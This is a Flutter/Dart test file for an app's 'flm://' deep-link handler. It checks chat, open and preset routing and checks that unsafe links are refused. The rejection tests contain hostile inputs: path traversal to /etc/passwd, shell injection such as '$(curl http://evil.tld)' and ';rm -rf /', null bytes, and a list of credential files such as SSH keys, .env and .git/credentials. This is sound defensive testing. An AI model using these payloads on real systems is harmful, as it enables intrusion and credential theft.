import 'dart:convert' show jsonDecode, jsonEncode;
import 'dart:io';

import 'package:flutter/material.dart';
import 'package:flutter_riverpod/flutter_riverpod.dart';
import 'package:flutter_test/flutter_test.dart';

import 'package:ferrislm_app/main.dart';
import 'package:ferrislm_app/src/core/markdown/rust_markdown_bridge.dart';
import 'package:ferrislm_app/src/core/router/app_router.dart';
import 'package:ferrislm_app/src/core/router/route_paths.dart';
import 'package:ferrislm_app/src/features/composer/providers/composer_provider.dart';
import 'package:ferrislm_app/src/features/settings/data/settings_config_gateway.dart';
import 'package:ferrislm_app/src/features/settings/providers/settings_provider.dart';
import 'package:ferrislm_app/src/features/studio/models/studio_tab.dart';
import 'package:ferrislm_app/src/features/studio/providers/studio_provider.dart';
import 'package:ferrislm_app/src/services/deeplink_ffi_io.dart'
    show kMaxDeepLinkOpenFileBytes;
import 'package:ferrislm_app/src/services/deeplink_ffi_stub.dart' as web_stub;
import 'package:ferrislm_app/src/services/deeplink_security_policy.dart';
import 'package:ferrislm_app/src/services/deeplink_service.dart';

String _canonicalUriFilePath(String osPath) => osPath.replaceAll(r'\', '/');

const int _kWindowsPrivilegeNotHeldErrorCode = 1314;

String _createWorkspaceEscapeTarget({
  required Directory workspaceRoot,
  required Directory outsideDir,
  required File outsideSecret,
}) {
  final Link escapeLink = Link('${workspaceRoot.path}/escape.rs');
  try {
    escapeLink.createSync(outsideSecret.path);
    return escapeLink.path;
  } on FileSystemException catch (err) {
    if (!Platform.isWindows ||
        err.osError?.errorCode != _kWindowsPrivilegeNotHeldErrorCode) {
      rethrow;
    }
    final String junctionPath = '${workspaceRoot.path}\\escape_dir';
    final ProcessResult res = Process.runSync(
      'cmd',
      <String>['/C', 'mklink', '/J', junctionPath, outsideDir.path],
    );
    expect(
      res.exitCode,
      equals(0),
      reason: 'Failed creating NTFS directory junction: ${res.stderr}',
    );
    return '$junctionPath\\secret.txt';
  }
}

void main() {
  group('L84.I.3 / L102.G.1 DeepLinkService & FlmDeepLink Router Tests', () {
    test(
      'navigates flm://chat, flm://open (StudioTab.source), and flm://preset',
      () async {
        // Memory footprint: < 5 MB Riverpod container.
        final ProviderContainer container = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
          ],
        );
        addTearDown(container.dispose);

        final DeepLinkService service = container.read(
          deepLinkServiceProvider.notifier,
        );

        // 1. flm://chat?prompt=...
        final FlmDeepLink chatLink = await service.handleUri(
          'flm://chat?prompt=Audit%20memory%20budget',
        );
        expect(
          chatLink,
          equals(const FlmChatDeepLink(prompt: 'Audit memory budget')),
        );
        expect(container.read(routerProvider).currentRoute, AppRoute.chat);
        expect(container.read(composerProvider).text, 'Audit memory budget');
        expect(
          container.read(deepLinkServiceProvider).activeChatPrompt,
          'Audit memory budget',
        );

        // 2. flm://open?file=/abs/path&line=42 -> StudioTab.source reading real file contents
        final Directory tempDir = Directory.systemTemp.createTempSync(
          'flm_deeplink_open_',
        );
        addTearDown(() {
          if (tempDir.existsSync()) {
            tempDir.deleteSync(recursive: true);
          }
        });
        final File realSourceFile = File('${tempDir.path}/lib.rs');
        const String expectedSourceText =
            'pub fn compute_budget() -> usize {\n    42\n}\n';
        realSourceFile.writeAsStringSync(expectedSourceText);
        final String canonicalSourcePath =
            _canonicalUriFilePath(realSourceFile.path);
        final String encodedPath = Uri.encodeQueryComponent(
          canonicalSourcePath,
        );

        final FlmDeepLink openLink = await service.handleUri(
          'flm://open?file=$encodedPath&line=2',
          workspaceRoot: tempDir.path,
        );
        expect(
          openLink,
          equals(
            FlmOpenDeepLink(filePath: canonicalSourcePath, line: 2),
          ),
        );
        expect(container.read(routerProvider).currentRoute, AppRoute.studio);
        expect(container.read(studioProvider).activeTab, StudioTab.source);
        expect(container.read(studioProvider).isOpen, isTrue);
        expect(
          container.read(studioProvider).activeArtifact?.title,
          '$canonicalSourcePath:2',
        );
        expect(
          container.read(studioProvider).activeArtifact?.content,
          equals(expectedSourceText),
        );
        expect(container.read(deepLinkServiceProvider).lastError, isNull);
        expect(container.read(deepLinkServiceProvider).activeLine, 2);

        // 3. flm://preset?id=...
        final FlmDeepLink presetLink = await service.handleUri(
          'flm://preset?id=edge0-8b-coder',
        );
        expect(
          presetLink,
          equals(const FlmPresetDeepLink(presetId: 'edge0-8b-coder')),
        );
        expect(container.read(routerProvider).currentRoute, AppRoute.chat);
        expect(
          container.read(settingsProvider).activePreset,
          'edge0-8b-coder',
        );
        expect(
          container.read(composerProvider).selectedModelOverride,
          isNull,
        );
      },
    );

    test(
      'strictly rejects path traversal, null bytes, relative paths, and shell injection',
      () async {
        // Memory footprint: < 5 MB Riverpod container.
        final ProviderContainer container = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
          ],
        );
        addTearDown(container.dispose);

        final DeepLinkService service = container.read(
          deepLinkServiceProvider.notifier,
        );

        const List<String> rejectedUris = <String>[
          'flm://open?file=./test/../../../etc/passwd',
          'flm://open?file=/workspace/./test/../../../etc/passwd',
          'flm://open?file=/workspace/./etc/passwd',
          'flm://open?file=/workspace/../etc/passwd&line=1',
          'flm://open?file=../../etc/shadow',
          'flm://open?file=/workspace/%2e%2e/keys.pem',
          'flm://open?file=relative/path.rs&line=10',
          'flm://open?file=/workspace/main.rs%00.txt',
          r'flm://open?file=/workspace/$(whoami).rs',
          'flm://open?file=/workspace/`id`.rs',
          'flm://preset?id=../evil',
          'flm://preset?id=./test/../../../etc/passwd',
          'flm://preset?id=coder;rm -rf /',
          r'flm://chat?prompt=hello;$(curl http://evil.tld)',
          'https://example.com/chat?prompt=hi',
        ];

        for (final String uri in rejectedUris) {
          await expectLater(
            () => service.handleUri(uri),
            throwsA(isA<DeepLinkFormatException>()),
            reason: 'Expected $uri to be rejected',
          );
        }
        expect(
          container.read(deepLinkServiceProvider).lastError,
          isNotNull,
        );
      },
    );

    testWidgets(
      'FlmAutoTestHarness in main.dart dispatches initialDeepLinkUri through DeepLinkService',
      (WidgetTester tester) async {
        // Memory footprint: < 10 MB widget wrapper.
        final Directory harnessWorkspace = Directory.systemTemp.createTempSync(
          'flm_deeplink_harness_',
        );
        addTearDown(() {
          if (harnessWorkspace.existsSync()) {
            harnessWorkspace.deleteSync(recursive: true);
          }
        });
        final Directory srcDir = Directory('${harnessWorkspace.path}/src')
          ..createSync(recursive: true);
        final File mainRs = File('${srcDir.path}/main.rs')
          ..writeAsStringSync('fn main() {}\n');
        final String canonicalMainRs = _canonicalUriFilePath(mainRs.path);
        final String encodedMainRs = Uri.encodeQueryComponent(canonicalMainRs);

        final ProviderContainer container = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
            deepLinkWorkspaceRootProvider.overrideWithValue(
              harnessWorkspace.path,
            ),
          ],
        );
        addTearDown(container.dispose);

        await tester.runAsync(() async {
          await tester.pumpWidget(
            UncontrolledProviderScope(
              container: container,
              child: FlmAutoTestHarness(
                initialDeepLinkUri: 'flm://open?file=$encodedMainRs&line=12',
                child: const MaterialApp(home: SizedBox.shrink()),
              ),
            ),
          );
          await tester.pump();
          await Future<void>.delayed(const Duration(milliseconds: 50));
        });
        await tester.pump();

        expect(container.read(routerProvider).currentRoute, AppRoute.studio);
        expect(container.read(studioProvider).activeTab, StudioTab.source);
        expect(
          container.read(deepLinkServiceProvider).activeFilePath,
          canonicalMainRs,
        );
        expect(container.read(deepLinkServiceProvider).activeLine, 12);
      },
    );

    test(
      'FlmAutoTestHarness.shouldPollTriggerFiles disables polling in release mode unless explicitly enabled',
      () {
        expect(
          FlmAutoTestHarness.shouldPollTriggerFiles(
            isWeb: true,
            isReleaseMode: false,
            environment: const <String, String>{},
          ),
          isFalse,
        );
        expect(
          FlmAutoTestHarness.shouldPollTriggerFiles(
            isWeb: false,
            isReleaseMode: false,
            environment: const <String, String>{},
          ),
          isTrue,
        );
        expect(
          FlmAutoTestHarness.shouldPollTriggerFiles(
            isWeb: false,
            isReleaseMode: true,
            environment: const <String, String>{},
          ),
          isFalse,
        );
        expect(
          FlmAutoTestHarness.shouldPollTriggerFiles(
            isWeb: false,
            isReleaseMode: true,
            environment: const <String, String>{'FLM_ENABLE_TEST_HARNESS': '1'},
          ),
          isTrue,
        );
      },
    );

    test(
      'Gate R (Finding 1): FlmOpenDeepLink fails closed without workspace root, rejects /etc/passwd, ~/.ssh/id_ed25519, .env, symlinks, /dev/zero, FIFOs, and >2MiB files, and routes Web stub via WASM RPC',
      () async {
        addTearDown(() {
          RustMarkdownBridge.debugOverrideTerminalDispatchJson = null;
        });

        final ProviderContainer unconfiguredContainer = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
          ],
        );
        addTearDown(unconfiguredContainer.dispose);

        final DeepLinkService unconfiguredService = unconfiguredContainer.read(
          deepLinkServiceProvider.notifier,
        );

        final Directory tempRoot = Directory.systemTemp.createTempSync(
          'flm_deeplink_sec_',
        );
        addTearDown(() {
          if (tempRoot.existsSync()) {
            tempRoot.deleteSync(recursive: true);
          }
        });
        final File validInWorkspace = File('${tempRoot.path}/safe_module.rs')
          ..writeAsStringSync('pub const SAFE: bool = true;\n');

        // 1. No active workspace root -> even a valid file must fail closed.
        await expectLater(
          () => unconfiguredService.handleUri(
            'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(validInWorkspace.path))}',
          ),
          throwsA(isA<DeepLinkFormatException>()),
          reason:
              'flm://open must fail closed when no workspace root is configured',
        );
        expect(
          unconfiguredContainer.read(studioProvider).activeArtifact,
          isNull,
        );

        final ProviderContainer wsContainer = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
            deepLinkWorkspaceRootProvider.overrideWithValue(tempRoot.path),
          ],
        );
        addTearDown(wsContainer.dispose);
        final DeepLinkService wsService = wsContainer.read(
          deepLinkServiceProvider.notifier,
        );

        // 2. /etc/passwd & /dev/zero must be rejected even when workspaceRoot is active.
        for (final String blockedSysPath in <String>[
          '/etc/passwd',
          '/etc/shadow',
          '/dev/zero',
        ]) {
          await expectLater(
            () => wsService.handleUri(
              'flm://open?file=${Uri.encodeQueryComponent(blockedSysPath)}',
            ),
            throwsA(isA<DeepLinkFormatException>()),
            reason: 'flm://open must reject $blockedSysPath',
          );
        }

        // 3. Sensitive ~/.ssh/id_ed25519 and .env inside workspace must be rejected, while .env.example is allowed.
        final Directory sshDir = Directory('${tempRoot.path}/.ssh')
          ..createSync(recursive: true);
        final File sshKeyFile = File('${sshDir.path}/id_ed25519')
          ..writeAsStringSync('PRIVATE_KEY_MATERIAL');
        final File envSecretFile = File('${tempRoot.path}/.env')
          ..writeAsStringSync('OPENAI_API_KEY=secret');
        final File envProdFile = File('${tempRoot.path}/.env.production')
          ..writeAsStringSync('PROD_SECRET=1');
        final File envExampleFile = File('${tempRoot.path}/.env.example')
          ..writeAsStringSync('OPENAI_API_KEY=your_key_here\n');

        for (final File sensitiveFile in <File>[
          sshKeyFile,
          envSecretFile,
          envProdFile,
        ]) {
          await expectLater(
            () => wsService.handleUri(
              'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(sensitiveFile.path))}',
            ),
            throwsA(isA<DeepLinkFormatException>()),
            reason: 'flm://open must reject ${sensitiveFile.path}',
          );
        }

        final String canonicalEnvExample =
            _canonicalUriFilePath(envExampleFile.path);
        final FlmDeepLink envExampleOpened = await wsService.handleUri(
          'flm://open?file=${Uri.encodeQueryComponent(canonicalEnvExample)}',
        );
        expect(
          envExampleOpened,
          equals(FlmOpenDeepLink(filePath: canonicalEnvExample)),
        );
        expect(
          wsContainer.read(studioProvider).activeArtifact?.content,
          equals('OPENAI_API_KEY=your_key_here\n'),
        );

        // 4. Symlink / junction inside workspace pointing outside workspace must be rejected.
        final Directory outsideDir = Directory.systemTemp.createTempSync(
          'flm_deeplink_outside_',
        );
        addTearDown(() {
          if (outsideDir.existsSync()) {
            outsideDir.deleteSync(recursive: true);
          }
        });
        final File outsideSecret = File('${outsideDir.path}/secret.txt')
          ..writeAsStringSync('OUTSIDE_WORKSPACE_SECRET');
        final String escapeTargetPath = _createWorkspaceEscapeTarget(
          workspaceRoot: tempRoot,
          outsideDir: outsideDir,
          outsideSecret: outsideSecret,
        );

        await expectLater(
          () => wsService.handleUri(
            'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(escapeTargetPath))}',
          ),
          throwsA(isA<DeepLinkFormatException>()),
          reason: 'flm://open must reject symlinks escaping workspace root',
        );

        // 5. Named FIFO inside workspace must be rejected before opening without blocking.
        if (Platform.isLinux || Platform.isMacOS) {
          final String fifoPath = '${tempRoot.path}/blocking_pipe.txt';
          final ProcessResult mkfifoRes =
              await Process.run('mkfifo', <String>[fifoPath]);
          expect(mkfifoRes.exitCode, equals(0));
          await expectLater(
            () => wsService.handleUri(
              'flm://open?file=${Uri.encodeQueryComponent(fifoPath)}',
            ),
            throwsA(isA<DeepLinkFormatException>()),
            reason: 'flm://open must reject FIFO special files without hanging',
          );
        }

        // 6. Oversized file (> 2 MiB) must abort cleanly via bounded stream.
        final File oversizedFile = File('${tempRoot.path}/oversized.txt')
          ..writeAsBytesSync(
            List<int>.filled(kMaxDeepLinkOpenFileBytes + 64, 0x41),
          );
        await expectLater(
          () => wsService.handleUri(
            'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(oversizedFile.path))}',
          ),
          throwsA(isA<DeepLinkFormatException>()),
          reason: 'flm://open must reject files exceeding 2 MiB limit',
        );

        // 7. Valid regular file inside workspace succeeds cleanly.
        await wsService.handleUri(
          'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(validInWorkspace.path))}&line=1',
        );
        expect(
          wsContainer.read(studioProvider).activeArtifact?.content,
          equals('pub const SAFE: bool = true;\n'),
        );

        // 8. Web stub routes platformParseDeeplinkFfi through RustMarkdownBridge.tryDispatchTerminalRpc
        //    and fails clearly on unavailable / terminal_rpc_error instead of returning null.
        final String? unavailableWebJson =
            web_stub.platformParseDeeplinkFfi('flm://chat?prompt=hi');
        expect(unavailableWebJson, isNotNull);
        final Map<String, Object?> unavailableDecoded =
            jsonDecode(unavailableWebJson!) as Map<String, Object?>;
        expect(unavailableDecoded['ok'], isFalse);
        expect(
          unavailableDecoded['error'].toString(),
          contains('unavailable'),
        );

        RustMarkdownBridge.debugOverrideTerminalDispatchJson =
            (_) => jsonEncode(
                  const <String, Object?>{
                    'type': 'terminal_rpc_error',
                    'status': 'error',
                    'error': 'unrecognized RPC',
                  },
                );
        final Map<String, Object?> rpcErrDecoded = jsonDecode(
          web_stub.platformParseDeeplinkFfi('flm://chat?prompt=hi')!,
        ) as Map<String, Object?>;
        expect(rpcErrDecoded['ok'], isFalse);

        RustMarkdownBridge.debugOverrideTerminalDispatchJson =
            (String reqJson) {
          final Map<String, Object?> req =
              jsonDecode(reqJson) as Map<String, Object?>;
          expect(req['type'], equals('parse_deeplink'));
          return jsonEncode(const <String, Object?>{
            'ok': true,
            'deeplink': <String, Object?>{
              'kind': 'chat',
              'prompt': 'Parsed via WASM RPC',
            },
          });
        };
        final Map<String, Object?> wasmOkDecoded = jsonDecode(
          web_stub.platformParseDeeplinkFfi(
            'flm://chat?prompt=Parsed%20via%20WASM%20RPC',
          )!,
        ) as Map<String, Object?>;
        expect(wasmOkDecoded['ok'], isTrue);
      },
    );

    test(
      'Gate R (Round-2 Area 1): FlmOpenDeepLink blocks workspace secrets (agent.local.toml, secrets.toml, id_rsa, .git/config, *.pem, *.env), allows .env.sample, and rejects Windows drive/UNC roots',
      () async {
        final Directory tempRoot = Directory.systemTemp.createTempSync(
          'flm_deeplink_round2_',
        );
        addTearDown(() {
          if (tempRoot.existsSync()) {
            tempRoot.deleteSync(recursive: true);
          }
        });

        final ProviderContainer wsContainer = ProviderContainer(
          overrides: <Override>[
            settingsConfigGatewayProvider.overrideWithValue(
              BrowserSettingsConfigGateway(),
            ),
            deepLinkWorkspaceRootProvider.overrideWithValue(tempRoot.path),
          ],
        );
        addTearDown(wsContainer.dispose);
        final DeepLinkService wsService = wsContainer.read(
          deepLinkServiceProvider.notifier,
        );

        final List<String> blockedRelPaths = <String>[
          'agent.local.toml',
          'secrets.toml',
          'id_rsa',
          'id_ed25519.pub',
          '.git/config',
          '.git/credentials',
          '.ferrislm/session.json',
          '.flm/token',
          '.kube/config',
          '.docker/config.json',
          '.npmrc',
          '.pypirc',
          'ssh_vault',
          '.envrc',
          'production.env',
          'tls.pem',
          'signing.key',
          'client.p12',
          'cert.pfx',
        ];
        for (final String rel in blockedRelPaths) {
          final File f = File('${tempRoot.path}/$rel')
            ..createSync(recursive: true)
            ..writeAsStringSync('SECRET_MATERIAL');
          await expectLater(
            () => wsService.handleUri(
              'flm://open?file=${Uri.encodeQueryComponent(_canonicalUriFilePath(f.path))}',
            ),
            throwsA(isA<DeepLinkFormatException>()),
            reason: 'flm://open must reject workspace secret path $rel',
          );
        }

        final File envSample = File('${tempRoot.path}/.env.sample')
          ..writeAsStringSync('API_KEY=placeholder\n');
        final String canonicalEnvSample = _canonicalUriFilePath(envSample.path);
        final FlmDeepLink sampleLink = await wsService.handleUri(
          'flm://open?file=${Uri.encodeQueryComponent(canonicalEnvSample)}',
        );
        expect(
          sampleLink,
          equals(FlmOpenDeepLink(filePath: canonicalEnvSample)),
        );

        final File safeRs = File('${tempRoot.path}/lib.rs')
          ..writeAsStringSync('pub fn ok() {}\n');
        for (final String rootCandidate in <String>[
          '/',
          r'C:\',
          'c:/',
          r'\\?\C:\',
          r'\\fileserver\share',
          r'\\?\UNC\fileserver\share\',
        ]) {
          await expectLater(
            () => wsService.dispatch(
              FlmOpenDeepLink(filePath: safeRs.path),
              workspaceRoot: rootCandidate,
            ),
            throwsA(isA<DeepLinkFormatException>()),
            reason:
                'flm://open must reject filesystem/drive/UNC root "$rootCandidate"',
          );
        }

        // Direct Windows extended-prefix, drive/UNC root, and case-insensitive containment checks.
        expect(
          DeepLinkSecurityPolicy.isPathStrictlyInsideWorkspace(
            canonicalTarget: r'\\?\c:\workspace\repo\src\main.rs',
            canonicalRoot: r'C:\Workspace\Repo',
            isWindows: true,
          ),
          isTrue,
        );
        expect(
          DeepLinkSecurityPolicy.isPathStrictlyInsideWorkspace(
            canonicalTarget: r'c:\workspace\repo_sibling\src\main.rs',
            canonicalRoot: r'C:\Workspace\Repo',
            isWindows: true,
          ),
          isFalse,
        );
        expect(
          DeepLinkSecurityPolicy.isPathStrictlyInsideWorkspace(
            canonicalTarget: r'c:\workspace\repo',
            canonicalRoot: r'C:\Workspace\Repo',
            isWindows: true,
          ),
          isFalse,
        );
        expect(
          DeepLinkSecurityPolicy.isPathStrictlyInsideWorkspace(
            canonicalTarget: r'C:\secret.txt',
            canonicalRoot: r'\\?\C:\',
            isWindows: true,
          ),
          isFalse,
        );
      },
    );
  });
}
